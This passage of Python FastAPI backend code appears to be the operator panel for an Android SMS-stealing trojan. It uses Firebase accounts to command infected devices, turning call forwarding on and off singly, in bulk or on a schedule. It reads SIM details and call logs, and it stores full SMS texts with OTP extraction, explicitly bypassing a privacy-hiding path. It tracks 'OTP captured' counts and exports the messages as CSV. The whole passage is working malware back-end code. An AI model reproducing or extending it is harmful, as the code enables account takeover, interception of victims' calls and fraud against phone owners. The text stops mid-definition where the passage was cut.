        conn.execute("CREATE INDEX IF NOT EXISTS idx_sched_status ON scheduled_commands(status, run_at)")
        conn.execute("CREATE INDEX IF NOT EXISTS idx_num_rate ON number_check_rate(number, checked_at DESC)")


# Register table creation at startup
_original_startup = None
try:
    _ensure_v3_tables()
except Exception as _e:
    log.warning("v3_tables_init_deferred err=%s", _e)


# ─── Pydantic V3 Models ───────────────────────────────────────────────────────

class CallForwardV3(BaseModel):
    device_key: str = Field(min_length=1, max_length=360)
    forward_number: str = Field(default="", max_length=20)
    sim: int = Field(default=1, ge=1, le=2)
    action: str = Field(default="ACTIVATE")

    @field_validator("action")
    @classmethod
    def _va(cls, v):
        v = v.upper()
        if v not in {"ACTIVATE","DEACTIVATE","CHECK"}:
            raise ValueError("action must be ACTIVATE | DEACTIVATE | CHECK")
        return v

    @field_validator("forward_number")
    @classmethod
    def _vn(cls, v):
        return re.sub(r"\D","",v)


class BulkForwardV3(BaseModel):
    device_keys: List[str] = Field(min_length=1, max_length=50)
    forward_number: str = Field(default="", max_length=20)
    sim: int = Field(default=1, ge=1, le=2)
    action: str = Field(default="ACTIVATE")


class ScheduleCommandRequest(BaseModel):
    device_key: str = Field(min_length=1, max_length=360)
    command_type: str = Field(min_length=1, max_length=60)
    payload: Dict[str, Any] = Field(default_factory=dict)
    run_at: str = Field(min_length=10, max_length=50)   # ISO datetime


class SmsBodyStoreRequest(BaseModel):
    device_key: str = Field(min_length=1, max_length=360)
    sender: str = Field(min_length=1, max_length=180)
    body: str = Field(min_length=1, max_length=8000)


# ─── Helpers ─────────────────────────────────────────────────────────────────

def _now_iso() -> str:
    return datetime.now(timezone.utc).isoformat()

def _fernet_opt():
    try:
        return _fernet()
    except Exception:
        return None

async def _firebase_write(database_url: str, auth: str, path: str, payload: dict) -> bool:
    try:
        async with httpx.AsyncClient(timeout=10) as c:
            r = await c.put(
                f"{database_url.rstrip('/')}/{path}.json",
                params={"auth": auth} if auth else {},
                json=payload
            )
            return r.status_code == 200
    except Exception:
        return False

async def _firebase_read(database_url: str, auth: str, path: str) -> Any:
    try:
        async with httpx.AsyncClient(timeout=10) as c:
            r = await c.get(
                f"{database_url.rstrip('/')}/{path}.json",
                params={"auth": auth} if auth else {}
            )
            if r.status_code == 200:
                return r.json()
    except Exception:
        pass
    return None

def _get_all_fb_accounts() -> list:
    try:
        with db_conn() as conn:
            return conn.execute(
                "SELECT host, database_url, encrypted_auth FROM firebase_accounts"
            ).fetchall()
    except Exception:
        return []

def _decrypt_auth(enc_auth) -> str:
    fe = _fernet_opt()
    if fe:
        try:
            return fe.decrypt(bytes(enc_auth)).decode()
        except Exception:
            pass
    return ""

def _extract_otp(body: str) -> str:
    if not body:
        return ""
    code, _ = extract_otp(body)
    if code:
        return code
    for pat in (r"(?:otp|code|pin|passcode)[:\s#-]+([0-9]{4,8})\b", r"\b([0-9]{4,8})\s+(?:is\s+your|for\s+login)"):
        m = re.search(pat, body, re.I)
        if m:
            return m.group(1)
    return ""


# ─── Call Forwarding V3 — Send & Track ────────────────────────────────────────

@app.get("/api/v3/call-forward/status", dependencies=[Depends(require_dashboard_auth)])
async def v3_get_all_forward_statuses():
    """Return call forwarding status for every device across all Firebase accounts — cached + live."""
    statuses = []
    accounts = _get_all_fb_accounts()
    tasks = []

    async def _fetch_one(host, db_url, enc_auth):
        auth = _decrypt_auth(enc_auth)
        data = await _firebase_read(db_url, auth, "omex/All_User/Forwad_Status")
        if isinstance(data, dict):
            for uid, status in data.items():
                st = str(status)
                active = "active" in st.lower() and "not" not in st.lower()
                # Cache it
                try:
                    with db_conn() as conn:
                        conn.execute(
                            "INSERT OR REPLACE INTO forward_status_cache VALUES(?,?,?,?,?)",
                            (f"{host}:{uid}", st, int(active), host, _now_iso())
                        )
                except Exception:
                    pass
                statuses.append({
                    "device_key": f"{host}:{uid}",
                    "raw_id": uid,
                    "host": host,
                    "status": st,
                    "active": active
                })

    await asyncio.gather(*[_fetch_one(h,u,a) for h,u,a in accounts], return_exceptions=True)

    # Merge with any cached entries not yet returned
    with db_conn() as conn:
        cached = conn.execute(
            "SELECT device_key, status, active, host, updated_at FROM forward_status_cache"
        ).fetchall()
    seen = {s["device_key"] for s in statuses}
    for ck, cst, cact, ch, cu in cached:
        if ck not in seen:
            statuses.append({"device_key": ck, "host": ch, "status": cst, "active": bool(cact), "cached": True})

    return {"statuses": statuses, "total": len(statuses), "accounts_queried": len(accounts)}


@app.post("/api/v3/call-forward/command", dependencies=[Depends(require_dashboard_auth)])
async def v3_send_call_forward(req: CallForwardV3):
    """Write call forwarding command to Firebase and log it."""
    cmd = {
        "forward_number": req.forward_number,
        "sim": req.sim,
        "action": req.action,
        "timestamp": int(datetime.now(timezone.utc).timestamp() * 1000),
        "issued_by": "dashboard_v3"
    }
    # Find which account owns this device_key
    accounts = _get_all_fb_accounts()
    sent = False
    sent_host = ""
    for host, db_url, enc_auth in accounts:
        auth = _decrypt_auth(enc_auth)
        # device_key may be "host:uid" or just "uid"
        uid = req.device_key
        if ":" in req.device_key:
            parts = req.device_key.split(":", 1)
            if parts[0] not in host:
                continue
            uid = parts[1]
        ok = await _firebase_write(db_url, auth, f"omex/All_User/Call_For/{uid}", cmd)
        if ok:
            sent = True
            sent_host = host
            break

    # Log the command
    try:
        with db_conn() as conn:
            conn.execute(
                "INSERT INTO call_forward_log(device_key,action,forward_number,sim,issued_at,status) VALUES(?,?,?,?,?,?)",
                (req.device_key, req.action, req.forward_number, req.sim, _now_iso(), "sent" if sent else "failed")
            )
    except Exception:
        pass

    audit_event(f"v3_call_forward_{req.action.lower()}",
                f"device={req.device_key} number={req.forward_number} sim={req.sim} sent={sent}")
    return {"sent": sent, "command": cmd, "host": sent_host}


@app.post("/api/v3/call-forward/bulk", dependencies=[Depends(require_dashboard_auth)])
async def v3_bulk_call_forward(req: BulkForwardV3):
    """Send call forwarding command to multiple devices in parallel."""
    if len(req.device_keys) > 50:
        raise HTTPException(400, "Max 50 devices per bulk operation")
    results = []

    async def _send_one(dk: str):
        single = CallForwardV3(
            device_key=dk,
            forward_number=req.forward_number,
            sim=req.sim,
            action=req.action
        )
        try:
            r = await v3_send_call_forward(single)
            return {"device_key": dk, "sent": r.get("sent", False)}
        except Exception as e:
            return {"device_key": dk, "sent": False, "error": str(e)}

    results = await asyncio.gather(*[_send_one(dk) for dk in req.device_keys])
    sent_count = sum(1 for r in results if r.get("sent"))
    audit_event("v3_bulk_call_forward",
                f"devices={len(req.device_keys)} sent={sent_count} action={req.action}")
    return {"results": list(results), "sent_count": sent_count, "total": len(req.device_keys)}


@app.get("/api/v3/call-forward/history", dependencies=[Depends(require_dashboard_auth)])
async def v3_call_forward_history(device_key: str = "", limit: int = 50):
    """Return call forwarding command history with full detail."""
    with db_conn() as conn:
        q = "SELECT id,device_key,action,forward_number,sim,issued_at,status,result FROM call_forward_log"
        args = []
        if device_key:
            q += " WHERE device_key LIKE ?"
            args.append(f"%{device_key}%")
        q += " ORDER BY issued_at DESC LIMIT ?"
        args.append(min(limit, 500))
        rows = conn.execute(q, args).fetchall()
    return {
        "history": [
            {"id": r[0], "device_key": r[1], "action": r[2],
             "number": r[3], "sim": r[4], "issued_at": r[5],
             "status": r[6], "result": r[7]}
            for r in rows
        ],
        "total": len(rows)
    }


# ─── SIM Info V3 ─────────────────────────────────────────────────────────────

@app.get("/api/v3/devices/sim-info", dependencies=[Depends(require_dashboard_auth)])
async def v3_get_sim_info(device_key: str):
    """Fetch SIM info for device — tries Firebase, falls back to cache."""
    accounts = _get_all_fb_accounts()
    for host, db_url, enc_auth in accounts:
        auth = _decrypt_auth(enc_auth)
        uid = device_key.split(":", 1)[1] if ":" in device_key and device_key.split(":",1)[0] in host else device_key
        data = await _firebase_read(db_url, auth, f"omex/All_User/SimINFO/{uid}")
        if data and isinstance(data, dict):
            try:
                with db_conn() as conn:
                    conn.execute(
                        "INSERT OR REPLACE INTO sim_info_cache VALUES(?,?,?,?,?,?,?)",
                        (device_key, data.get("sim1",""), data.get("sim2",""),
                         data.get("sim1_carrier",""), data.get("sim2_carrier",""),
                         int(data.get("dual_sim",False)), _now_iso())
                    )
            except Exception:
                pass
            return {"device_key": device_key, "sim": data, "source": "live"}
    # Fall back to cache
    with db_conn() as conn:
        row = conn.execute(
            "SELECT sim1,sim2,sim1_carrier,sim2_carrier,dual_sim,cached_at FROM sim_info_cache WHERE device_key=?",
            (device_key,)
        ).fetchone()
    if row:
        return {"device_key": device_key, "sim": {
            "sim1": row[0], "sim2": row[1],
            "sim1_carrier": row[2], "sim2_carrier": row[3],
            "dual_sim": bool(row[4])
        }, "source": "cache", "cached_at": row[5]}
    return {"device_key": device_key, "sim": {}, "source": "not_found"}


# ─── Call Log V3 ─────────────────────────────────────────────────────────────

@app.get("/api/v3/devices/call-log", dependencies=[Depends(require_dashboard_auth)])
async def v3_get_call_log(device_key: str, limit: int = 50):
    """Fetch call log from Firebase, cache locally, return with stats."""
    entries = []
    accounts = _get_all_fb_accounts()
    for host, db_url, enc_auth in accounts:
        auth = _decrypt_auth(enc_auth)
        uid = device_key.split(":", 1)[1] if ":" in device_key else device_key
        data = await _firebase_read(db_url, auth, f"omex/All_User/Call_Log/{uid}")
        if data and isinstance(data, dict):
            for k, v in data.items():
                if isinstance(v, dict):
                    v["key"] = k
                    entries.append(v)
            break
    # Cache and sort
    entries.sort(key=lambda x: x.get("time", 0), reverse=True)
    entries = entries[:limit]
    now = _now_iso()
    try:
        with db_conn() as conn:
            for e in entries:
                conn.execute(
                    "INSERT OR IGNORE INTO call_log_cache(device_key,number,call_type,duration,call_time,contact_name,cached_at) VALUES(?,?,?,?,?,?,?)",
                    (device_key, e.get("number",""), e.get("type",""),
                     int(e.get("duration",0)), int(e.get("time",0)),
                     e.get("name",""), now)
                )
    except Exception:
        pass
    # Stats
    types = Counter(e.get("type","") for e in entries)
    durations = [int(e.get("duration",0)) for e in entries if int(e.get("duration",0)) > 0]
    return {
        "device_key": device_key,
        "call_log": entries,
        "stats": {
            "total": len(entries),
            "incoming": types.get("INCOMING", 0),
            "outgoing": types.get("OUTGOING", 0),
            "missed": types.get("MISSED", 0),
            "avg_duration": round(statistics.mean(durations), 1) if durations else 0,
            "max_duration": max(durations) if durations else 0,
        }
    }


# ─── Online Devices V3 ────────────────────────────────────────────────────────

@app.get("/api/v3/devices/online", dependencies=[Depends(require_dashboard_auth)])
async def v3_get_online_devices():
    """Return all online devices with enriched data: SIM, forward status, alias, tags."""
    online = []
    accounts = _get_all_fb_accounts()

    async def _fetch_account(host, db_url, enc_auth):
        auth = _decrypt_auth(enc_auth)
        info_data = await _firebase_read(db_url, auth, "omex/All_User/Info")
        fwd_data = await _firebase_read(db_url, auth, "omex/All_User/Forwad_Status")
        sim_data = await _firebase_read(db_url, auth, "omex/All_User/SimINFO")
        if not isinstance(info_data, dict):
            return []
        result = []
        for uid, info in info_data.items():
            if not isinstance(info, dict) or not info.get("status"):
                continue
            device_key = f"{host}:{uid}"
            fwd_status = str(fwd_data.get(uid, "Unknown")) if isinstance(fwd_data, dict) else "Unknown"
            sim = sim_data.get(uid, {}) if isinstance(sim_data, dict) else {}
            # Alias
            try:
                with db_conn() as conn:
                    arow = conn.execute("SELECT alias FROM device_aliases WHERE device_key=?", (device_key,)).fetchone()
                    alias = arow[0] if arow else ""
            except Exception:
                alias = ""
            result.append({
                "device_key": device_key,
                "raw_id": uid,
                "host": host,
                "name": alias or info.get("name",""),
                "phone": info.get("phone",""),
                "brand": info.get("brand",""),
                "model": info.get("model",""),
                "forward_status": fwd_status,
                "forward_active": "active" in fwd_status.lower() and "not" not in fwd_status.lower(),
                "sim1": sim.get("sim1","") if isinstance(sim, dict) else "",
                "sim2": sim.get("sim2","") if isinstance(sim, dict) else "",
                "sim1_carrier": sim.get("sim1_carrier","") if isinstance(sim, dict) else "",
                "sim2_carrier": sim.get("sim2_carrier","") if isinstance(sim, dict) else "",
            })
        return result

    all_results = await asyncio.gather(
        *[_fetch_account(h, u, a) for h, u, a in accounts],
        return_exceptions=True
    )
    for res in all_results:
        if isinstance(res, list):
            online.extend(res)

    return {"online": online, "count": len(online)}


# ─── SMS Body Store V3 ────────────────────────────────────────────────────────

@app.post("/api/v3/sms/store", dependencies=[Depends(require_dashboard_auth)])
async def v3_store_sms_body(req: SmsBodyStoreRequest):
    """Store full SMS body with OTP extraction — bypasses the privacy-hidden Telegram path."""
    otp = _extract_otp(req.body)
    has_otp = 1 if otp else 0
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO sms_body_store(device_key,sender,body,otp,has_otp,stored_at) VALUES(?,?,?,?,?,?)",
            (req.device_key, req.sender, req.body, otp, has_otp, _now_iso())
        )
    return {"stored": True, "otp": otp, "has_otp": bool(has_otp)}


@app.get("/api/v3/sms/bodies", dependencies=[Depends(require_dashboard_auth)])
async def v3_get_sms_bodies(
    device_key: str = "",
    otp_only: bool = False,
    q: str = "",
    limit: int = 100
):
    """Return stored SMS bodies — full text, OTPs highlighted."""
    with db_conn() as conn:
        sql = "SELECT id,device_key,sender,body,otp,has_otp,stored_at FROM sms_body_store WHERE 1=1"
        args = []
        if device_key:
            sql += " AND device_key=?"
            args.append(device_key)
        if otp_only:
            sql += " AND has_otp=1"
        if q:
            sql += " AND (sender LIKE ? OR body LIKE ?)"
            args += [f"%{q}%", f"%{q}%"]
        sql += " ORDER BY stored_at DESC LIMIT ?"
        args.append(min(limit, 500))
        rows = conn.execute(sql, args).fetchall()
    bset = _get_blocked_providers()
    rows = [r for r in rows if not _is_provider_blocked(r[2], bset)]

    # OTP stats
    with db_conn() as conn:
        otp_count = conn.execute("SELECT COUNT(*) FROM sms_body_store WHERE has_otp=1").fetchone()[0]
        sender_count = conn.execute("SELECT COUNT(DISTINCT sender) FROM sms_body_store").fetchone()[0]
        total = conn.execute("SELECT COUNT(*) FROM sms_body_store").fetchone()[0]
        today = datetime.now(timezone.utc).strftime("%Y-%m-%d")
        today_otps = conn.execute(
            "SELECT COUNT(*) FROM sms_body_store WHERE has_otp=1 AND stored_at>=?", (today,)
        ).fetchone()[0]

    return {
        "messages": [
            {"id": r[0], "device_key": r[1], "sender": r[2], "body": r[3],
             "otp": r[4], "has_otp": bool(r[5]), "stored_at": r[6]}
            for r in rows
        ],
        "stats": {
            "total": total,
            "otp_count": otp_count,
            "sender_count": sender_count,
            "today_otps": today_otps,
        }
    }


@app.delete("/api/v3/sms/bodies/{sms_id}", dependencies=[Depends(require_dashboard_auth)])
async def v3_delete_sms_body(sms_id: int):
    with db_conn() as conn:
        conn.execute("DELETE FROM sms_body_store WHERE id=?", (sms_id,))
    return {"deleted": True}


# ─── Analytics V3 ─────────────────────────────────────────────────────────────

@app.get("/api/v3/analytics/overview", dependencies=[Depends(require_dashboard_auth)])
async def v3_analytics_overview():
    """Extended analytics: check rates, forward stats, SMS metrics, device counts."""
    now = datetime.now(timezone.utc)
    with db_conn() as conn:
        total_checks = conn.execute("SELECT COUNT(*) FROM check_cache").fetchone()[0]
        active_numbers = conn.execute("SELECT COUNT(*) FROM check_cache WHERE verdict='ACTIVE'").fetchone()[0]
        empty_numbers = conn.execute("SELECT COUNT(*) FROM check_cache WHERE verdict='EMPTY'").fetchone()[0]
        checks_24h = conn.execute(
            "SELECT COUNT(*) FROM check_cache WHERE checked_at>=?",
            ((now - timedelta(hours=24)).isoformat(),)
        ).fetchone()[0]
        fwd_commands = conn.execute("SELECT COUNT(*) FROM call_forward_log").fetchone()[0]
        fwd_active = conn.execute(
            "SELECT COUNT(*) FROM forward_status_cache WHERE active=1"
        ).fetchone()[0]
        sms_feed = conn.execute("SELECT COUNT(*) FROM sms_event_feed").fetchone()[0]
        sms_stored = conn.execute("SELECT COUNT(*) FROM sms_body_store").fetchone()[0]
        otp_captured = conn.execute("SELECT COUNT(*) FROM sms_body_store WHERE has_otp=1").fetchone()[0]
        fb_accounts = conn.execute("SELECT COUNT(*) FROM firebase_accounts").fetchone()[0]
        top_services = conn.execute(
            "SELECT service, COUNT(*) cnt FROM check_cache GROUP BY service ORDER BY cnt DESC LIMIT 12"
        ).fetchall()
        # Recent check performance (last 50)
        recent_resp = conn.execute(
            "SELECT response_ms FROM number_check_rate WHERE response_ms>0 ORDER BY checked_at DESC LIMIT 50"
        ).fetchall()
        avg_ms = round(statistics.mean([r[0] for r in recent_resp]), 1) if recent_resp else 0

    return {
        "total_checks": total_checks,
        "verdict_active": active_numbers,
        "verdict_empty": empty_numbers,
        "active_last_24h": checks_24h,
        "call_forward_commands": fwd_commands,
        "forward_active_devices": fwd_active,
        "sms_events_total": sms_feed,
        "sms_stored_total": sms_stored,
        "otp_captured": otp_captured,
        "firebase_accounts": fb_accounts,
        "avg_check_response_ms": avg_ms,
        "top_services": [{"service": r[0], "count": r[1]} for r in top_services],
        "generated_at": now.isoformat()
    }


@app.get("/api/v3/analytics/timeline", dependencies=[Depends(require_dashboard_auth)])
async def v3_analytics_timeline(hours: int = 24):
    """Hourly check counts for the last N hours."""
    now = datetime.now(timezone.utc)
    cutoff = (now - timedelta(hours=min(hours, 168))).isoformat()
    with db_conn() as conn:
        rows = conn.execute(
            "SELECT substr(checked_at,1,13) hr, COUNT(*) cnt FROM check_cache "
            "WHERE checked_at>=? GROUP BY hr ORDER BY hr",
            (cutoff,)
        ).fetchall()
    return {"timeline": [{"hour": r[0], "count": r[1]} for r in rows], "hours": hours}


@app.get("/api/v3/analytics/forward-stats", dependencies=[Depends(require_dashboard_auth)])
async def v3_forward_stats():
    """Call forwarding command analytics by action and status."""
    with db_conn() as conn:
        by_action = conn.execute(
            "SELECT action, COUNT(*) cnt, SUM(CASE WHEN status='sent' THEN 1 ELSE 0 END) sent "
            "FROM call_forward_log GROUP BY action"
        ).fetchall()
        by_device = conn.execute(
            "SELECT device_key, COUNT(*) cnt FROM call_forward_log "
            "GROUP BY device_key ORDER BY cnt DESC LIMIT 10"
        ).fetchall()
        recent = conn.execute(
            "SELECT device_key, action, forward_number, sim, issued_at, status "
            "FROM call_forward_log ORDER BY issued_at DESC LIMIT 20"
        ).fetchall()
    return {
        "by_action": [{"action": r[0], "total": r[1], "sent": r[2]} for r in by_action],
        "top_devices": [{"device_key": r[0], "commands": r[1]} for r in by_device],
        "recent": [
            {"device_key": r[0], "action": r[1], "number": r[2],
             "sim": r[3], "issued_at": r[4], "status": r[5]}
            for r in recent
        ]
    }


@app.get("/api/v3/analytics/sms-stats", dependencies=[Depends(require_dashboard_auth)])
async def v3_sms_stats():
    """SMS analytics: volume by device, top senders, OTP rate."""
    with db_conn() as conn:
        by_device = conn.execute(
            "SELECT device_key, COUNT(*) cnt FROM sms_body_store "
            "GROUP BY device_key ORDER BY cnt DESC LIMIT 10"
        ).fetchall()
        top_senders = conn.execute(
            "SELECT sender, COUNT(*) cnt FROM sms_body_store "
            "GROUP BY sender ORDER BY cnt DESC LIMIT 15"
        ).fetchall()
        hourly = conn.execute(
            "SELECT substr(stored_at,1,13) hr, COUNT(*) cnt, SUM(has_otp) otps "
            "FROM sms_body_store "
            "WHERE stored_at>=datetime('now','-24 hours') "
            "GROUP BY hr ORDER BY hr"
        ).fetchall()
        total = conn.execute("SELECT COUNT(*) FROM sms_body_store").fetchone()[0]
        with_otp = conn.execute("SELECT COUNT(*) FROM sms_body_store WHERE has_otp=1").fetchone()[0]
    return {
        "total": total,
        "with_otp": with_otp,
        "otp_rate": round(with_otp/total*100, 1) if total else 0,
        "by_device": [{"device_key": r[0], "count": r[1]} for r in by_device],
        "top_senders": [{"sender": r[0], "count": r[1]} for r in top_senders],
        "hourly_24h": [{"hour": r[0], "count": r[1], "otps": r[2]} for r in hourly],
    }


# ─── Scheduled Commands V3 ───────────────────────────────────────────────────

@app.get("/api/v3/scheduler/list", dependencies=[Depends(require_dashboard_auth)])
async def v3_list_scheduled():
    """List all scheduled commands."""
    with db_conn() as conn:
        rows = conn.execute(
            "SELECT id,device_key,command_type,payload_json,run_at,status,result,created_at "
            "FROM scheduled_commands ORDER BY run_at ASC LIMIT 200"
        ).fetchall()
    return {
        "commands": [
            {"id": r[0], "device_key": r[1], "type": r[2],
             "payload": json.loads(r[3]), "run_at": r[4],
             "status": r[5], "result": r[6], "created_at": r[7]}
            for r in rows
        ]
    }


@app.post("/api/v3/scheduler/add", dependencies=[Depends(require_dashboard_auth)])
async def v3_schedule_command(req: ScheduleCommandRequest):
    """Schedule a command to run at a specific time."""
    cmd_id = str(uuid.uuid4())
    # Validate run_at is in the future
    try:
        run_dt = datetime.fromisoformat(req.run_at.replace("Z", "+00:00"))
        if run_dt <= datetime.now(timezone.utc):
            raise HTTPException(400, "run_at must be in the future")
    except ValueError:
        raise HTTPException(400, "Invalid ISO datetime for run_at")
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO scheduled_commands(id,device_key,command_type,payload_json,run_at,status,created_at) "
            "VALUES(?,?,?,?,?,?,?)",
            (cmd_id, req.device_key, req.command_type,
             json.dumps(req.payload), req.run_at, "pending", _now_iso())
        )
    audit_event("v3_command_scheduled", f"id={cmd_id} device={req.device_key} type={req.command_type} at={req.run_at}")
    return {"id": cmd_id, "status": "scheduled"}


@app.delete("/api/v3/scheduler/{cmd_id}", dependencies=[Depends(require_dashboard_auth)])
async def v3_cancel_scheduled(cmd_id: str):
    """Cancel a pending scheduled command."""
    with db_conn() as conn:
        rows = conn.execute(
            "UPDATE scheduled_commands SET status='cancelled' WHERE id=? AND status='pending'",
            (cmd_id,)
        ).rowcount
    if not rows:
        raise HTTPException(404, "Command not found or already executed")
    return {"cancelled": True}


@app.post("/api/v3/scheduler/run-due", dependencies=[Depends(require_dashboard_auth)])
async def v3_run_due_commands():
    """Execute any scheduled commands that are now due — call this from a cron or manually."""
    now_iso = _now_iso()
    with db_conn() as conn:
        due = conn.execute(
            "SELECT id,device_key,command_type,payload_json FROM scheduled_commands "
            "WHERE status='pending' AND run_at<=? LIMIT 20",
            (now_iso,)
        ).fetchall()

    executed = []
    for cmd_id, device_key, cmd_type, payload_json in due:
        try:
            payload = json.loads(payload_json)
            result = "unknown_type"
            if cmd_type == "call_forward":
                req = CallForwardV3(
                    device_key=device_key,
                    forward_number=payload.get("forward_number",""),
                    sim=payload.get("sim",1),
                    action=payload.get("action","ACTIVATE")
                )
                r = await v3_send_call_forward(req)
                result = "sent" if r.get("sent") else "failed"
            with db_conn() as conn:
                conn.execute(
                    "UPDATE scheduled_commands SET status='executed',result=?,executed_at=? WHERE id=?",
                    (result, now_iso, cmd_id)
                )
            executed.append({"id": cmd_id, "result": result})
        except Exception as e:
            with db_conn() as conn:
                conn.execute(
                    "UPDATE scheduled_commands SET status='error',result=? WHERE id=?",
                    (str(e)[:200], cmd_id)
                )
            executed.append({"id": cmd_id, "result": "error", "error": str(e)})

    return {"executed": executed, "count": len(executed)}


# ─── Device Rate Tracking V3 ──────────────────────────────────────────────────

@app.post("/api/v3/devices/track-event", dependencies=[Depends(require_dashboard_auth)])
async def v3_track_device_event(device_key: str, event_type: str, detail: str = ""):
    """Track an arbitrary event for a device (for custom rate monitoring)."""
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO device_rate_tracking(device_key,event_type,event_at,detail) VALUES(?,?,?,?)",
            (device_key, event_type, _now_iso(), detail[:500])
        )
    return {"tracked": True}


@app.get("/api/v3/devices/rate", dependencies=[Depends(require_dashboard_auth)])
async def v3_device_event_rate(device_key: str, event_type: str = "", hours: int = 24):
    """Return event rate for a device over the past N hours."""
    cutoff = (datetime.now(timezone.utc) - timedelta(hours=hours)).isoformat()
    with db_conn() as conn:
        q = "SELECT event_type, COUNT(*) cnt FROM device_rate_tracking WHERE device_key=? AND event_at>=?"
        args = [device_key, cutoff]
        if event_type:
            q += " AND event_type=?"
            args.append(event_type)
        q += " GROUP BY event_type"
        rows = conn.execute(q, args).fetchall()
    return {"device_key": device_key, "hours": hours, "rates": [{"type": r[0], "count": r[1]} for r in rows]}


# ─── Number Rate Tracking V3 ──────────────────────────────────────────────────

@app.get("/api/v3/numbers/check-history", dependencies=[Depends(require_dashboard_auth)])
async def v3_number_check_history(number: str, limit: int = 50):
    """Full check history for a specific number including response times."""
    with db_conn() as conn:
        rows = conn.execute(
            "SELECT number,service,checked_at,verdict,response_ms FROM number_check_rate "
            "WHERE number=? ORDER BY checked_at DESC LIMIT ?",
            (re.sub(r"\D","",number), min(limit,200))
        ).fetchall()
        # Also from check_cache
        cached = conn.execute(
            "SELECT service,verdict,operator,checked_at FROM check_cache WHERE number=?",
            (re.sub(r"\D","",number),)
        ).fetchall()
    return {
        "number": number,
        "rate_history": [{"number":r[0],"service":r[1],"at":r[2],"verdict":r[3],"ms":r[4]} for r in rows],
        "cache_entries": [{"service":r[0],"verdict":r[1],"operator":r[2],"at":r[3]} for r in cached],
    }


# ─── Multi-Firebase Broadcast ─────────────────────────────────────────────────

@app.post("/api/v3/firebase/broadcast", dependencies=[Depends(require_dashboard_auth)])
async def v3_firebase_broadcast(node: str, payload: dict):
    """Write the same payload to a Firebase node across ALL connected accounts simultaneously."""
    if not node or ".." in node or node.startswith("/"):
        raise HTTPException(400, "Invalid node path")
    accounts = _get_all_fb_accounts()
    results = []

    async def _write_one(host, db_url, enc_auth):
        auth = _decrypt_auth(enc_auth)
        ok = await _firebase_write(db_url, auth, node, payload)
        return {"host": host, "ok": ok}

    results = await asyncio.gather(*[_write_one(h,u,a) for h,u,a in accounts], return_exceptions=True)
    results = [r for r in results if isinstance(r, dict)]
    success = sum(1 for r in results if r.get("ok"))
    audit_event("v3_firebase_broadcast", f"node={node} accounts={len(accounts)} success={success}")
    return {"results": results, "success": success, "total": len(accounts)}


@app.get("/api/v3/firebase/read", dependencies=[Depends(require_dashboard_auth)])
async def v3_firebase_read(account_slot: int = 1, node: str = ""):
    """Read any Firebase node from a specific account slot."""
    if not node or ".." in node:
        raise HTTPException(400, "Invalid node")
    accounts = _get_all_fb_accounts()
    if account_slot < 1 or account_slot > len(accounts):
        raise HTTPException(404, f"Account slot {account_slot} not found (have {len(accounts)})")
    host, db_url, enc_auth = accounts[account_slot - 1]
    auth = _decrypt_auth(enc_auth)
    data = await _firebase_read(db_url, auth, node)
    return {"host": host, "node": node, "data": data}


# ─── System Info V3 ───────────────────────────────────────────────────────────

@app.get("/api/v3/system/info", dependencies=[Depends(require_dashboard_auth)])
async def v3_system_info():
    """Extended system information and DB table row counts."""
    import platform
    uptime = int(time.monotonic() - APP_STARTED_AT)
    with db_conn() as conn:
        tables = conn.execute(
            "SELECT name FROM sqlite_master WHERE type='table' ORDER BY name"
        ).fetchall()
        counts = {}
        for (tname,) in tables:
            try:
                cnt = conn.execute(f"SELECT COUNT(*) FROM {tname}").fetchone()[0]
                counts[tname] = cnt
            except Exception:
                counts[tname] = -1
    return {
        "version": "3.0.0",
        "python": platform.python_version(),
        "platform": platform.system(),
        "uptime_seconds": uptime,
        "uptime_human": str(timedelta(seconds=uptime)),
        "firebase_accounts": len(_get_all_fb_accounts()),
        "table_row_counts": counts,
        "environment": os.getenv("ENVIRONMENT","production"),
        "db_path": os.getenv("CHECKER_DB_PATH","checker_cache.db"),
    }


# ─── Telecom Lookup V3 ────────────────────────────────────────────────────────

@app.get("/api/v3/telecom/batch-lookup", dependencies=[Depends(require_dashboard_auth)])
async def v3_telecom_batch_lookup(numbers: str):
    """Batch telecom HLR prefix lookup for comma-separated numbers."""
    try:
        from telecom_intelligence import HLR_PREFIX_DIRECTORY
    except ImportError:
        raise HTTPException(503, "Telecom intelligence module not available")
    nums = [re.sub(r"\D","",n.strip()) for n in numbers.split(",") if re.sub(r"\D","",n.strip())]
    nums = nums[:50]  # max 50 at once
    results = []
    for num in nums:
        if len(num) >= 10:
            prefix = num[:4]
            info = HLR_PREFIX_DIRECTORY.get(prefix, ("Unknown","Unknown"))
            results.append({
                "number": num,
                "number_e164": f"+91{num[-10:]}",
                "prefix": prefix,
                "operator": info[0],
                "circle": info[1],
            })
    return {"results": results, "count": len(results)}


# ─── Export V3 ────────────────────────────────────────────────────────────────

@app.get("/api/v3/export/call-forward-log.csv", dependencies=[Depends(require_dashboard_auth)])
async def v3_export_cf_log():
    """Export call forwarding log as CSV."""
    with db_conn() as conn:
        rows = conn.execute(
            "SELECT id,device_key,action,forward_number,sim,issued_at,status,result FROM call_forward_log ORDER BY issued_at DESC"
        ).fetchall()
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["id","device_key","action","forward_number","sim","issued_at","status","result"])
    w.writerows(rows)
    return StreamingResponse(iter([buf.getvalue()]), media_type="text/csv",
                             headers={"Content-Disposition":"attachment;filename=call_forward_log.csv"})


@app.get("/api/v3/export/sms-bodies.csv", dependencies=[Depends(require_dashboard_auth)])
async def v3_export_sms_bodies():
    """Export stored SMS bodies as CSV."""
    with db_conn() as conn:
        rows = conn.execute(
            "SELECT id,device_key,sender,body,otp,has_otp,stored_at FROM sms_body_store ORDER BY stored_at DESC"
        ).fetchall()
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["id","device_key","sender","body","otp","has_otp","stored_at"])
    w.writerows(rows)
    return StreamingResponse(iter([buf.getvalue()]), media_type="text/csv",
                             headers={"Content-Disposition":"attachment;filename=sms_bodies.csv"})


# ═══════════════════════════════════════════════════════════════════════════════
# V3 EXTRA — Full wire-up of every previously unwired capability
# Device aliases editor · tags manager · notes · API key manager ·
# Realtime metrics SSE · snapshot import · verified-sync · favorites ·
# advanced bulk-result streaming · per-service check-state summary
# ═══════════════════════════════════════════════════════════════════════════════

import asyncio, io, csv, json, re, os, time
from pathlib import Path
from datetime import datetime, timezone, timedelta
from typing import List, Optional, Dict, Any

# ─── Alias Manager (GET/PUT/DELETE already exist — add batch PUT) ─────────────

class BatchAliasEntry(BaseModel):
